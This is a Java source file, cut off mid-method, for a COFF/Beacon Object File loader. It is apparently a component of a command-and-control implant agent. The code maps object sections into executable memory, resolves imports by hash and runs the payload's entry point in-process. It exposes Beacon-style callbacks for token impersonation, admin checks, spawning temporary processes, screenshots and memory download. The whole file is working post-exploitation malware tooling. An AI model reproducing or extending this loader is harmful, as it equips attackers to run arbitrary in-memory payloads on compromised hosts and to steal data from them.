import java.lang.reflect.Array;
import java.lang.reflect.Method;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.util.HashMap;
import java.util.Map;
import java.util.Optional;

/**
 * Pic.java - COFF (PIC / BOF) loader on top of the java.lang.foreign (FFM) API.
 *
 * Mirrors src_beacon/beacon/bof_loader.cpp + beacon_functions.cpp:
 *   - every section is mapped into its own native buffer, in section order;
 *   - relocations follow the section-relative scheme of ProcessRelocations();
 *   - imports are resolved by DJB2 hash of the symbol name (BeaconFunctions)
 *     or through "module$func@n" with SymbolLookup;
 *   - the entry point is called as void entry(char* args, int len).
 *
 * The FFM API is used reflectively, so the whole agent still compiles with
 * 'javac --release 8'. On a JVM without FFM (8/9/10) the loader reports itself
 * as unavailable and only the built-in commands work, like the C agent.
 *
 * JDK 17/18 ship FFM as a preview: run with
 * 'java --enable-preview --add-modules java.lang.foreign -jar agent.jar'.
 */
final class Pic {

	// ---- COFF layout ----
	private static final int HDR_SECTIONS = 2;
	private static final int HDR_SYM_POINTER = 8;
	private static final int HDR_SYM_COUNT = 12;
	private static final int SEC_RAW_SIZE = 16;
	private static final int SEC_RAW_PTR = 20;
	private static final int SEC_RELOC_PTR = 24;
	private static final int SEC_RELOC_COUNT = 32;
	private static final int SYM_VALUE = 8;
	private static final int SYM_SECTION = 12;
	private static final int SYM_TYPE = 16;
	private static final int REL_VA = 0;
	private static final int REL_SYM_INDEX = 4;
	private static final int REL_TYPE = 8;

	private static final int MACHINE_I386 = 0x014c;
	private static final int CLASS_EXTERNAL = 2;
	private static final int CLASS_EXTERNAL_DEF = 6;

	private static final int MAX_SECTIONS = 25;
	// C: MAP_FUNCTIONS_SIZE 4096 bytes => 512 function-pointer slots
	private static final int MAP_FUNCTIONS = 512;

	// ---- BeaconOutput / error types ----
	private static final int CALLBACK_AX_SCREENSHOT = 0x81;
	private static final int CALLBACK_AX_DOWNLOAD_MEM = 0x82;
	private static final int BOF_ERROR_PARSE = 0x101;
	private static final int BOF_ERROR_SYMBOL = 0x102;
	private static final int BOF_ERROR_MAX_FUNCS = 0x103;
	private static final int BOF_ERROR_ENTRY = 0x104;

	// ---- FFM surface, resolved once ----
	private static boolean ready;
	private static Object linker;
	private static Object layoutAddr, layoutInt, layoutLong;
	/** Public aliases of the two layouts the built-in commands need. */
	static Object ADDRESS, JAVA_INT;
	private static Object scratch;
	private static Class<?> addrCarrier;
	private static Class<?> clsSegment;
	private static Class<?> clsMemoryLayout;
	private static Method mAddress, mAsByteBuffer, mReinterpret, mOfAddress, mOfArray, mByteSize;
	private static Method mAlloc, mRealloc, mFdOf, mFdOfVoid, mUpcall, mDowncall, mFind, mLibrary, mInvoke, mClose;
	private static Object defaultLookup;
	// fixed-slot descriptors for the two variadic Beacon APIs
	private static final Object[] UP_LAYOUTS = new Object[6];
	private static java.util.Map<String, Long> stubCache;
	private static final Class<?>[] UP_PARAMS = objParams();
	private static final Object[] FMT_LAYOUTS = new Object[6];
	private static final Class<?>[] FMT_PARAMS = objParams();

	// ---- per-call state ----
	static boolean dbgOn;
	private static Packer out;
	private static long taskId;
	private static Object arena;
	private static Object[] lastVarargs = new Object[4];
	private static final Map<String, Object> MODULES = new HashMap<String, Object>();
	private static final Map<String, byte[]> VALUES = new HashMap<String, byte[]>();
	/** bumped by BeaconWakeup() so the poll loop can cut its sleep short */
	static volatile long wakeSeq;

	static {
		try {
			Class<?> clsLinker = Class.forName("java.lang.foreign.Linker");
			Class<?> clsArena = Class.forName("java.lang.foreign.Arena");
			Class<?> clsFd = Class.forName("java.lang.foreign.FunctionDescriptor");
			Class<?> clsLookup = Class.forName("java.lang.foreign.SymbolLookup");
			Class<?> clsMh = Class.forName("java.lang.invoke.MethodHandle");
			clsSegment = Class.forName("java.lang.foreign.MemorySegment");
			Class<?> clsLayout = Class.forName("java.lang.foreign.ValueLayout");
			// FunctionDescriptor.of/ofVoid are declared with the MemoryLayout interface
			Class<?> clsMemoryLayout = Class.forName("java.lang.foreign.MemoryLayout");
			Pic.clsMemoryLayout = clsMemoryLayout;
			Class<?> clsLayoutArray = Array.newInstance(clsMemoryLayout, 0).getClass();
			Class<?> clsOption = Class.forName("java.lang.foreign.Linker$Option");
			Class<?> clsLong = long.class;   // the FFM methods are declared with the primitive

			linker = clsLinker.getMethod("nativeLinker").invoke(null);
			layoutAddr = clsLayout.getField("ADDRESS").get(null);
			layoutInt = clsLayout.getField("JAVA_INT").get(null);
			layoutLong = clsLayout.getField("JAVA_LONG").get(null);
			addrCarrier = (Class<?>) clsLayout.getMethod("carrier").invoke(layoutAddr);

			mAddress = clsSegment.getMethod("address");
			mAsByteBuffer = clsSegment.getMethod("asByteBuffer");
			mReinterpret = clsSegment.getMethod("reinterpret", clsLong);
			mOfAddress = clsSegment.getMethod("ofAddress", clsLong);
			mOfArray = clsSegment.getMethod("ofArray", byte[].class);
			mByteSize = clsSegment.getMethod("byteSize");
			// unused on this path: cstr values are byte-scanned from asByteBuffer
			mAlloc = clsArena.getMethod("allocate", clsLong);
			// present on SegmentAllocator from JDK 22 on; null falls back to alloc+copy
			Method realloc = null;
			try { realloc = clsArena.getMethod("reallocate", clsSegment, clsLong); } catch (NoSuchMethodException ignored) {}
			mRealloc = realloc;
			mFdOf = clsFd.getMethod("of", clsMemoryLayout, clsLayoutArray);
			mFdOfVoid = clsFd.getMethod("ofVoid", clsLayoutArray);
			mUpcall = clsLinker.getMethod("upcallStub", clsMh, clsFd, clsArena, Array.newInstance(clsOption, 0).getClass());
			mDowncall = clsLinker.getMethod("downcallHandle", clsSegment, clsFd, Array.newInstance(clsOption, 0).getClass());
			mFind = clsLookup.getMethod("find", String.class);
			mLibrary = clsLookup.getMethod("libraryLookup", String.class, clsArena);
			mInvoke = clsMh.getMethod("invoke", Object[].class);
			mClose = clsArena.getMethod("close");
			// static on JDK 21 (receiver ignored), instance on JDK 22+ -- one call fits both
			defaultLookup = clsLinker.getMethod("defaultLookup").invoke(linker);
			UP_LAYOUTS[0] = layoutInt; UP_LAYOUTS[1] = layoutAddr;
			UP_LAYOUTS[2] = layoutInt; UP_LAYOUTS[3] = layoutAddr;
			UP_LAYOUTS[4] = layoutInt; UP_LAYOUTS[5] = layoutAddr;
			FMT_LAYOUTS[0] = layoutAddr; FMT_LAYOUTS[1] = layoutAddr;
			FMT_LAYOUTS[2] = layoutInt; FMT_LAYOUTS[3] = layoutAddr;
			FMT_LAYOUTS[4] = layoutInt; FMT_LAYOUTS[5] = layoutAddr;
			ADDRESS = layoutAddr;
			JAVA_INT = layoutInt;
			ready = true;
		} catch (Throwable t) {
			ready = false;
		_initError = t;
		}
	}

	static Throwable _initError;

	private Pic() {}

	/** False when the JVM has no usable FFM API (then only built-in commands work). */
	static boolean isAvailable() {
		return ready;
	}

	// ================= entry point =================

	/**
	 * Execute one COFF blob. Returns the packer holding the flat COMMAND_EXEC_BOF_OUT
	 * (51) records, or null when the blob cannot be executed.
	 */
	static Packer execute(byte[] coff, String entryName, byte[] args, long id) {
		if (!ready || coff == null || coff.length < 20 || entryName == null) return null;
		out = new Packer();
		taskId = id;
		arena = null;
		long[] secAddr = new long[0];
		int[] secSize = new int[0];
		try {
			arena = Class.forName("java.lang.foreign.Arena").getMethod("ofConfined").invoke(null);
			stubCache = new java.util.HashMap<String, Long>();
			int nSections = u16(coff, HDR_SECTIONS);
			int symPointer = u32(coff, HDR_SYM_POINTER);
			int symCount = u32(coff, HDR_SYM_COUNT);
			if (nSections <= 0 || nSections > MAX_SECTIONS) {
				record(BOF_ERROR_PARSE, null);
				return out;
			}
			if (symPointer <= 0 || symPointer + (long) symCount * 18 > coff.length) symCount = 0;

			Object[] sections = new Object[nSections];
			secAddr = new long[nSections];
			secSize = new int[nSections];
			for (int i = 0; i < nSections; i++) {
				int off = 20 + i * 40;
				if (off + 40 > coff.length) {
					record(BOF_ERROR_PARSE, null);
					freeSections(secAddr, secSize, i);
					return out;
				}
				int rawSize = u32(coff, off + SEC_RAW_SIZE);
				int rawPtr = u32(coff, off + SEC_RAW_PTR);
				// C: VirtualAlloc(SizeOfRawData + UNWIND_SLOT_SIZE) — 16 spare bytes for the unwind slot
				int bytes = Math.max(rawSize + 16, 1);
				long a = execAlloc(bytes);
				if (a == 0) {
					record(BOF_ERROR_PARSE, null);
					freeSections(secAddr, secSize, i);
					return out;
				}
				secAddr[i] = a;
				secSize[i] = bytes;
				sections[i] = mOfAddress.invoke(null, Long.valueOf(a));
				if (rawSize > 0 && rawPtr > 0 && rawPtr + rawSize <= coff.length) {
					ByteBuffer bb = buf(sections[i], rawSize);
					bb.position(0);
					bb.put(coff, rawPtr, rawSize);
				}
			}

			// mapFunctions: indirect slots for resolved imports, like the C loader
			Object mapFunctions = mAlloc.invoke(arena, (long) MAP_FUNCTIONS * 8);
			ByteBuffer mf = buf(mapFunctions, MAP_FUNCTIONS * 8);

			if (!relocate(coff, sections, secSize, mf, addr(mapFunctions), symPointer, symCount)) {
				freeSections(secAddr, secSize, nSections);
				return out;
			}

			long entry = findEntry(coff, symPointer, symCount, entryName, sections, nSections);
			if (entry == 0) {
				record(BOF_ERROR_ENTRY, null);
				return out;
			}

			// C: proc((char*)args, argsSize) — the raw argument block plus its length (bof_loader.cpp:568)
			int argsLen = args == null ? 0 : args.length;
			Object datap = argsLen == 0 ? null : nativeCopy(args);

			if (stub("uo", new Object[]{layoutInt, layoutAddr, layoutInt}, null,
					new Class<?>[]{int.class, Object.class, int.class}) == 0) return null;
			if (stub("up", UP_LAYOUTS, null, UP_PARAMS) == 0) return null;

			Object entrySeg = mOfAddress.invoke(null, Long.valueOf(entry));
			Object h = mDowncall.invoke(linker, entrySeg,
					fd(new Object[]{layoutAddr, layoutInt}, null), options());
			if (dbgOn) System.out.println("[pic] entry mh = " + h);
			Object[] callArgs = new Object[]{
					datap != null ? datap : mOfAddress.invoke(null, Long.valueOf(0L)),
					Integer.valueOf(argsLen)};
			if (dbgOn) System.out.println("[pic] callArgs=" + callArgs.length + " " + callArgs[0] + " " + callArgs[1]);
			((java.lang.invoke.MethodHandle) h).invokeWithArguments(java.util.Arrays.asList(callArgs));
			return out;
		} catch (Throwable t) {
			if (dbgOn) { System.out.println("[pic] execute FAILED: " + t); t.printStackTrace(System.out); }
			return null;
		} finally {
			closeArena();
			freeSections(secAddr, secSize, secAddr.length);
		}
	}

	private static void freeSections(long[] addrs, int[] sizes, int count) {
		for (int i = 0; i < count && i < addrs.length; i++)
			if (addrs[i] != 0) execFree(addrs[i], sizes[i]);
	}

	// ================= COFF internals =================

	private static long findEntry(byte[] coff, int symPointer, int symCount, String entryName,
			Object[] sections, int nSections) throws Exception {
		// C: PrepareEntryName() looks the entry up as "_<name>"; plain "<name>" is accepted too
		String under = "_" + entryName;
		for (int i = 0; i < symCount; i++) {
			int off = symPointer + i * 18;
			String nm = symbolName(coff, off, symPointer, symCount);
			if (!entryName.equals(nm) && !under.equals(nm)) continue;
			int sec = u16(coff, off + SYM_SECTION);
			if (sec < 1 || sec > nSections) return 0;
			return addr(sections[sec - 1]) + (u32(coff, off + SYM_VALUE) & 0xffffffffL);
		}
		return 0;
	}

	private static boolean relocate(byte[] coff, Object[] sections, int[] secSizes, ByteBuffer mf, long mfBase,
			int symPointer, int symCount) throws Exception {
		int nSections = u16(coff, HDR_SECTIONS);
		boolean amd64 = true;
		int machine = u16(coff, 0);
		amd64 = machine != MACHINE_I386;
		int used = 0;

		for (int s = 0; s < nSections; s++) {
			int secOff = 20 + s * 40;
			int relocCount = u16(coff, secOff + SEC_RELOC_COUNT);
			int relocPtr = u32(coff, secOff + SEC_RELOC_PTR);
			if (relocCount <= 0 || relocPtr <= 0) continue;
			ByteBuffer bb = buf(sections[s], secSizes[s]);
			long sectionBase = addr(sections[s]);

			for (int r = 0; r < relocCount; r++) {
				int ro = relocPtr + r * 10;
				if (ro + 10 > coff.length) return false;
				int va = u32(coff, ro + REL_VA);
				int symIndex = u32(coff, ro + REL_SYM_INDEX);
				int type = u16(coff, ro + REL_TYPE);
				if (symIndex >= symCount) {
					record(BOF_ERROR_PARSE, null);
					return false;
				}
				if (va < 0 || va + 8 > secSizes[s]) continue;

				int symOff = symPointer + symIndex * 18;
				int secNum = u16(coff, symOff + SYM_SECTION);
				long value = u32(coff, symOff + SYM_VALUE) & 0xffffffffL;
				int sclass = coff[symOff + SYM_TYPE] & 0xff;

				long proc;
				if (secNum > 0) {
					if (secNum > sections.length) continue;
					proc = addr(sections[secNum - 1]) + value;
				} else if (value == 0 && (sclass == CLASS_EXTERNAL || sclass == CLASS_EXTERNAL_DEF)) {
					String name = symbolName(coff, symOff, symPointer, symCount);
					Long a = resolve(name, amd64 ? 6 : 7);
					if (a == null) {
						record(BOF_ERROR_SYMBOL, name);
						return false;
					}
					if (used >= MAP_FUNCTIONS) {
						record(BOF_ERROR_MAX_FUNCS, null);
						return false;
					}
					mf.putLong(used * 8, a.longValue());
					proc = mfBase + used * 8;
					used++;
				} else {
					record(BOF_ERROR_SYMBOL, "Undefined symbol");
					return false;
				}

				if (amd64) {
					if (type == 1) {
						bb.putLong(va, bb.getLong(va) + proc);
					} else if (type == 3) {
						int base = (int) (addr(sections[secNum > 0 ? secNum - 1 : 0]) - addr(sections[0]) + value);
						bb.putInt(va, bb.getInt(va) + base);
					} else if (type >= 4 && type <= 9) {
						bb.putInt(va, (int) (bb.getInt(va) + proc - (sectionBase + va + 4 + (type - 4))));
					}
				} else {
					// IMAGE_REL_I386_DIR32 = 2, IMAGE_REL_I386_REL32 = 0x14 = 20
					if (type == 2) {
						bb.putInt(va, (int) (bb.getInt(va) + proc));
					} else if (type == 20) {
						bb.putInt(va, (int) (bb.getInt(va) + proc - (sectionBase + va + 4)));
					}
				}
			}
		}
		return true;
	}

	private static String symbolName(byte[] coff, int symOff, int symPointer, int symCount) {
		if (coff[symOff] == 0) {
			int from = (int) ((symPointer + (long) symCount * 18) + (u32(coff, symOff + 4) & 0xffffffffL));
			if (from < 0 || from >= coff.length) return "";
			int end = from;
			while (end < coff.length && coff[end] != 0) end++;
			return new String(coff, from, end - from, StandardCharsets.UTF_8);
		}
		int n = 0;
		while (n < 8 && coff[symOff + n] != 0) n++;
		return new String(coff, symOff, n, StandardCharsets.UTF_8);
	}

	/** BeaconFunctions by DJB2 hash, then "module$func@n" through SymbolLookup. */
	private static Long resolve(String symbol, int impLength) {
		if (dbgOn) System.out.println("[pic] resolve('" + symbol + "') len=" + (symbol == null ? -1 : symbol.length()));
		// FindProcBySymbol(): only names longer than the "imp_" prefix are resolved
		if (symbol == null || symbol.isEmpty()) return null;
		String rest = symbol.length() > impLength ? symbol.substring(impLength) : symbol;
		// some objects store the bare name, without any "__imp_"-style prefix
		if (impLength >= rest.length() || !rest.startsWith("_Z") && !symbol.startsWith("__imp_") && !symbol.startsWith("_imp_"))
			rest = symbol;
		Long h = byHash(djb2(rest));
		if (dbgOn) System.out.println("[pic] rest='" + rest + "' hash=0x" + Integer.toHexString(djb2(rest)) + " -> " + h);
		if (h != null) return h;
		// C++-compiled objects carry itanium-mangled names: "_Z13MemAllocLocalm"
		String plain = demangle(rest);
		if (plain != null) {
			h = byHash(djb2(plain));
			if (dbgOn) System.out.println("[pic] demangled='" + plain + "' -> " + h);
			if (h != null) return h;
		}
		int dollar = rest.indexOf('$');
		if (dollar > 0) {
			String module = rest.substring(0, dollar);
			String func = rest.substring(dollar + 1);
			int at = func.indexOf('@');
			if (at > 0) func = func.substring(0, at);
			return export(module, func);
		}
		return null;
	}

	private static int djb2(String s) {
		int hash = 1572;
		for (int i = 0; i < s.length(); i++) {
			char c = s.charAt(i);
			if (c >= 'A' && c <= 'Z') c = (char) (c + 32);
			hash = (hash << 5) + hash + c;
		}
		return hash;
	}

	/**
	 * Peel the identifier out of an itanium-mangled name: "_Z13MemAllocLocalm" -> "MemAllocLocal".
	 * A nested name ("_ZN...E") keeps its last identifier, which is the function itself.
	 * Returns null when the name does not start with the prefix or carries no length-prefixed id.
	 */
	private static String demangle(String name) {
		if (name == null || !name.startsWith("_Z")) return null;
		int i = 2;
		boolean nested = i < name.length() && name.charAt(i) == 'N';
		if (nested) i++;
		String last = null;
		while (i < name.length()) {
			char c = name.charAt(i);
			if (nested && c == 'E') break;
			if (c < '0' || c > '9') break;
			int len = 0;
			while (i < name.length() && name.charAt(i) >= '0' && name.charAt(i) <= '9') {
				len = len * 10 + (name.charAt(i) - '0');
				i++;
			}
			if (len <= 0 || i + len > name.length()) break;
			last = name.substring(i, i + len);
			i += len;
			if (!nested) break;
		}
		if (nested && last != null && i < name.length() && name.charAt(i) != 'E') {
			// operator codes carry no length prefix ("nw"/"dl"/"C1"): keep them after the class
			int end = name.indexOf('E', i);
			if (end < 0) end = name.length();
			if (end > i) last = last + "." + name.substring(i, end);
		}
		return last;
	}

	private static Long byHash(int hash) {
		switch (hash) {
			case 0x3a3f9b41: return stub("dataParse", new Object[]{layoutAddr, layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, Object.class, int.class});
			case 0xa3aad9b1: return stub("dataInt", new Object[]{layoutAddr}, layoutInt, new Class<?>[]{Object.class});
			case 0x3a79ae96: return stub("dataShort", new Object[]{layoutAddr}, layoutInt, new Class<?>[]{Object.class});
			case 0x792460a8: return stub("dataLength", new Object[]{layoutAddr}, layoutInt, new Class<?>[]{Object.class});
			case 0xaf9d1a81: return stub("dataExtract", new Object[]{layoutAddr, layoutAddr}, layoutAddr,
					new Class<?>[]{Object.class, Object.class});
			case 0xe1f90ffd: return stub("uo", new Object[]{layoutInt, layoutAddr, layoutInt}, null,
					new Class<?>[]{int.class, Object.class, int.class});
			case 0xe411de3f: return stub("up", UP_LAYOUTS, null, UP_PARAMS);
			case 0xde6f0c40: return stub("formatAlloc", new Object[]{layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, int.class});
			case 0xdf9ef2b8: return stub("formatReset", new Object[]{layoutAddr}, null, new Class<?>[]{Object.class});
			case 0xac9aff0d: return stub("formatAppend", new Object[]{layoutAddr, layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, Object.class, int.class});
			case 0xcfb8e1e8: return stub("formatPrintf", FMT_LAYOUTS, null, FMT_PARAMS);
			case 0x8350c50f: return stub("formatToString", new Object[]{layoutAddr, layoutAddr}, layoutAddr,
					new Class<?>[]{Object.class, Object.class});
			case 0x8aa15ab7: return stub("formatFree", new Object[]{layoutAddr}, null, new Class<?>[]{Object.class});
			case 0x8fd66460: return stub("formatInt", new Object[]{layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, int.class});
			case 0x115b247a: return stub("useToken", new Object[]{layoutAddr}, layoutInt, new Class<?>[]{Object.class});
			case 0x84387705: return stub("revertToken", new Object[]{}, null, new Class<?>[]{});
			case 0x4d34c8b1: return stub("isAdmin", new Object[]{}, layoutInt, new Class<?>[]{});
			case 0x99e43fee: return stub("toWideChar", new Object[]{layoutAddr}, layoutAddr, new Class<?>[]{Object.class});
			case 0x175454f2: return stub("addValue", new Object[]{layoutAddr, layoutAddr}, layoutInt,
					new Class<?>[]{Object.class, Object.class});
			case 0x132c1909: return stub("getValue", new Object[]{layoutAddr}, layoutAddr, new Class<?>[]{Object.class});
			case 0xb772ea57: return stub("removeValue", new Object[]{layoutAddr}, layoutInt, new Class<?>[]{Object.class});
			case 0x495c25a4: return stub("axScreenshot", new Object[]{layoutAddr, layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, Object.class, int.class});
			case 0x5c8fc8ce: return stub("axDownloadMemory", new Object[]{layoutAddr, layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, Object.class, int.class});
			// the local-heap helpers of utils.cpp, in both the plain and the Beacon- spelling
			case 0x61ec5dd9: case 0x6d278701: return stub("memAllocLocal", new Object[]{layoutInt}, layoutAddr,
					new Class<?>[]{int.class});
			case 0x826224f0: case 0xc0c8c918: return stub("memFreeLocal", new Object[]{layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, int.class});
			case 0xb91da270: case 0x7fc7b598: return stub("memReallocLocal", new Object[]{layoutAddr, layoutInt}, layoutAddr,
					new Class<?>[]{Object.class, int.class});
			/// the rest of BeaconFunctions[] in bof_loader.cpp
			case 0xc9df6b58: return stub("beaconGetSpawnTo", new Object[]{layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, int.class});
			case 0x3a613e77: return stub("beaconSpawnTemporaryProcess",
					new Object[]{layoutInt, layoutInt, layoutAddr, layoutAddr}, layoutInt,
					new Class<?>[]{int.class, int.class, Object.class, Object.class});
			case 0x68ff8a73: return stub("beaconCleanupProcess", new Object[]{layoutAddr}, null, new Class<?>[]{Object.class});
			case 0x6db87516: return stub("beaconRegisterThreadCallback", new Object[]{layoutAddr, layoutAddr}, layoutInt,
					new Class<?>[]{Object.class, Object.class});
			case 0x816703d9: return stub("beaconUnregisterThreadCallback", new Object[]{}, layoutInt, new Class<?>[]{});
			case 0xf3334cb9: return stub("beaconWakeup", new Object[]{}, null, new Class<?>[]{});
			case 0x0848788f: return stub("beaconGetStopJobEvent", new Object[]{}, layoutAddr, new Class<?>[]{});
			// ---- beyond the C table: the beacon's own C++ units (config.cpp / Crypt.cpp / Packer.cpp) ----
			case 0x4fef7a75: return stub("getProfileLocal", new Object[]{}, layoutAddr, new Class<?>[]{});
			case 0x57a28b50: return stub("getProfileSizeLocal", new Object[]{}, layoutInt, new Class<?>[]{});
			case 0x3dd324c8: return stub("decryptRc4", new Object[]{layoutAddr, layoutInt, layoutAddr, layoutInt}, null,
					new Class<?>[]{Object.class, int.class, Object.class, int.class});
			case 0xb64081ef: return stub("memcpyLocal", new Object[]{layoutAddr, layoutAddr, layoutInt}, layoutAddr,
					new Class<?>[]{Object.class, Object.class, int.class});
			case 0xb640c48f: return stub("memsetLocal", new Object[]{layoutAddr, layoutInt, layoutInt}, layoutAddr,
					new Class<?>[]{Object.class, int.class, int.class});
			// Packer.cpp, keyed by "<class>.<source-name>" from the nested mangling
			case 0x1206c0fc: return stub("packerCtor", new Object[]{layoutAddr, layoutAddr, layoutLong}, null,
					new Class<?>[]{Object.class, Object.class, long.class});
			case 0x1206c11d: return stub("packerDtor", new Object[]{layoutAddr}, null, new Class<?>[]{Object.class});
			case 0x1206c2ad: return stub("packerNew", new Object[]{layoutLong}, layoutAddr, new Class<?>[]{long.class});
			case 0x1206c158: return stub("packerDelete", new Object[]{layoutAddr}, null, new Class<?>[]{Object.class});
			case 0x6f56f9fe: return stub("packerData", new Object[]{layoutAddr}, layoutAddr, new Class<?>[]{Object.class});
			case 0xfb560b5e: return stub("packerUnpack8", new Object[]{layoutAddr}, layoutInt, new Class<?>[]{Object.class});
			case 0x661776ab: return stub("packerUnpack32", new Object[]{layoutAddr}, layoutInt, new Class<?>[]{Object.class});
			case 0xacc07368: return stub("packerUnpackBytesCopy", new Object[]{layoutAddr, layoutAddr}, layoutAddr,
					new Class<?>[]{Object.class, Object.class});
			default: return null;
		}
	}

	private static Long export(String module, String func) {
		try {
			Object lookup = MODULES.get(module);
			if (lookup == null) {
				lookup = mLibrary.invoke(null, module, arena);
				MODULES.put(module, lookup);
			}
			Optional<?> found = (Optional<?>) mFind.invoke(lookup, func);
			if (found == null || !found.isPresent()) return null;
			return Long.valueOf(addr(found.get()));
		} catch (Throwable t) {
			return null;
		}
	}

	// ================= reflection plumbing =================

	/** Allocate native memory in the active confined arena, else in the global one. */
	static Object allocate(long size) throws Exception {
		return mAlloc.invoke(arena != null ? arena : global(), size);
	}

	/** Native ByteBuffer view of a segment (or raw address); size 0 keeps the original extent. */
	static ByteBuffer buffer(Object segment, int size) throws Exception {
		return buf(segment, size);
	}

	/** kernel32 export, tolerating both the bare and the .dll module name. */
	static Object kern32(String fn, Object[] layouts, Object ret, Object[] args) throws Throwable {
		Object r = call("kernel32", fn, layouts, ret, args);
		if (r == null) r = call("kernel32.dll", fn, layouts, ret, args);
		return r;
	}

	/** One-shot downcall of a module export; null when the symbol is missing. */
	static Object call(String module, String fn, Object[] layouts, Object ret, Object[] args) throws Throwable {
		Object lookup = MODULES.get(module);
		if (lookup == null) {
			lookup = mLibrary.invoke(null, module, arena != null ? arena : global());
			MODULES.put(module, lookup);
		}
		Optional<?> found = (Optional<?>) mFind.invoke(lookup, fn);
		if (found == null || !found.isPresent()) return null;
		Object h = mDowncall.invoke(linker, found.get(), fd(layouts, ret), options());
		Object[] fixed = new Object[layouts.length];
		for (int i = 0; i < fixed.length; i++) {
			Object a = i < args.length ? args[i] : null;
			if (a instanceof Number && layouts[i] == layoutAddr)
				a = mOfAddress.invoke(null, Long.valueOf(((Number) a).longValue()));
			fixed[i] = a != null ? a : zero(layouts[i]);
		}
		return ((java.lang.invoke.MethodHandle) h).invokeWithArguments(java.util.Arrays.asList(fixed));
	}

	/** Neutral value for a missing/optional downcall argument (List.of rejects nulls). */
	private static Object zero(Object layout) throws Exception {
		if (layout == null || layout == layoutInt) return Integer.valueOf(0);
		if (layout == layoutLong) return Long.valueOf(0L);
		if (layout == layoutAddr) return mOfAddress.invoke(null, Long.valueOf(0L));
		Class<?> c = (Class<?>) layout.getClass().getMethod("carrier").invoke(layout);
		if (c == byte.class) return Byte.valueOf((byte) 0);
		if (c == short.class) return Short.valueOf((short) 0);
		if (c == long.class) return Long.valueOf(0L);
		if (clsSegment.isAssignableFrom(c)) return mOfAddress.invoke(null, Long.valueOf(0L));
		return Integer.valueOf(0);
	}

	/** byte[] as a native segment, usable as a downcall argument. */
	static Object wrap(byte[] data) throws Exception {
		Object seg = mAlloc.invoke(arena != null ? arena : global(), (long) Math.max(data.length, 1));
		if (data.length > 0) buffer(seg, data.length).put(data);
		return seg;
	}

	/** BeaconRevertToken(): release the process token. */
	static void revert() {
		try { call("advapi32", "RevertToSelf", new Object[0], JAVA_INT, new Object[0]); } catch (Throwable ignored) {}
	}

	/** Symbol from the process itself (libc): mmap/munmap live here on both Windows and Linux. */
	private static Object findDefault(String fn) throws Exception {
		if (defaultLookup == null) return null;
		Optional<?> found = (Optional<?>) mFind.invoke(defaultLookup, fn);
		return (found == null || !found.isPresent()) ? null : found.get();
	}

	/** Executable native memory, like the C's VirtualAlloc(PAGE_EXECUTE_READWRITE): mmap(PROT_READ|WRITE|EXEC). */
	private static long execAlloc(long size) throws Throwable {
		Object f = findDefault("mmap");
		if (f == null) {
			// Windows image has no mmap: fall back to VirtualAlloc(PAGE_EXECUTE_READWRITE)
			Object r = kern32("VirtualAlloc",
					new Object[]{layoutAddr, layoutLong, layoutInt, layoutInt}, layoutAddr,
					new Object[]{Long.valueOf(0L), Long.valueOf(size), Integer.valueOf(0x3000), Integer.valueOf(0x40)});
			return r == null ? 0 : addr(r);
		}
		Object h = mDowncall.invoke(linker, f,
				fd(new Object[]{layoutAddr, layoutLong, layoutInt, layoutInt, layoutInt, layoutLong}, layoutAddr), options());
		Object r = ((java.lang.invoke.MethodHandle) h).invokeWithArguments(java.util.Arrays.asList(new Object[]{
				mOfAddress.invoke(null, Long.valueOf(0L)), Long.valueOf(size), Integer.valueOf(7),
				Integer.valueOf(0x22), Integer.valueOf(-1), Long.valueOf(0L)}));
		return addr(r);
	}

	private static void execFree(long a, long size) {
		try {
			Object f = findDefault("munmap");
			if (a == 0) return;
			if (f == null) {
				// MEM_RELEASE: the size is ignored, pass 0
				kern32("VirtualFree", new Object[]{layoutAddr, layoutLong, layoutInt}, layoutInt,
						new Object[]{Long.valueOf(a), Long.valueOf(0L), Integer.valueOf(0x8000)});
				return;
			}
			Object h = mDowncall.invoke(linker, f, fd(new Object[]{layoutAddr, layoutLong}, layoutInt), options());
			((java.lang.invoke.MethodHandle) h).invokeWithArguments(java.util.Arrays.asList(new Object[]{
					mOfAddress.invoke(null, Long.valueOf(a)), Long.valueOf(size)}));
		} catch (Throwable ignored) {}
	}

	private static Object global() throws Exception {
		if (scratch == null) scratch = Class.forName("java.lang.foreign.Arena").getMethod("global").invoke(null);
		return scratch;
	}

	private static Class<?>[] objParams() {
		return new Class<?>[]{Object.class, Object.class, Object.class, Object.class, Object.class, Object.class};
	}

	private static Object options() {
		try {
			return Array.newInstance(Class.forName("java.lang.foreign.Linker$Option"), 0);
		} catch (ClassNotFoundException e) {
			return null;
		}
	}

	private static Object fd(Object[] layouts, Object ret) throws Exception {
		Object arr = layouts(layouts);
		if (ret == null) return mFdOfVoid.invoke(null, arr);
		return mFdOf.invoke(null, ret, arr);
	}

	private static Object layouts(Object[] layouts) {
		Object arr = Array.newInstance(clsMemoryLayout, layouts.length);
		for (int i = 0; i < layouts.length; i++) Array.set(arr, i, layouts[i]);
		return arr;
	}

	/** Create an upcall stub for a static target of this class; 0 on failure. */
	private static long stub(String name, Object[] layouts, Object ret, Class<?>[] declared) {
		// one stub per target: the FFM keeps the invoker for the last stub created on an Arena
		if (stubCache != null) {
			Long cached = stubCache.get(name);
			if (cached != null) return cached.longValue();
		}
		try {
			Class<?> rtype = retType(ret);
			java.lang.invoke.MethodHandle mh = java.lang.invoke.MethodHandles.lookup()
					.findStatic(Pic.class, name, java.lang.invoke.MethodType.methodType(rtype, declared))
					.asType(adapterType(ret, layouts));
			Object stubAddr = mUpcall.invoke(linker, mh, fd(layouts, ret), arena, options());
			long a = addr(stubAddr);
			if (stubCache != null) stubCache.put(name, Long.valueOf(a));
			if (dbgOn) System.out.println("[pic] stub " + name + " = 0x" + Long.toHexString(a) + " n=" + layouts.length);
			return a;
		} catch (Throwable t) {
			if (dbgOn) System.out.println("[pic] stub " + name + " FAILED: " + t);
			return 0;
		}
	}

	/** Return type as declared on the target methods (the FFM carriers are added by asType). */
	private static Class<?> retType(Object ret) {
		if (ret == null) return void.class;
		if (ret == layoutInt) return int.class;
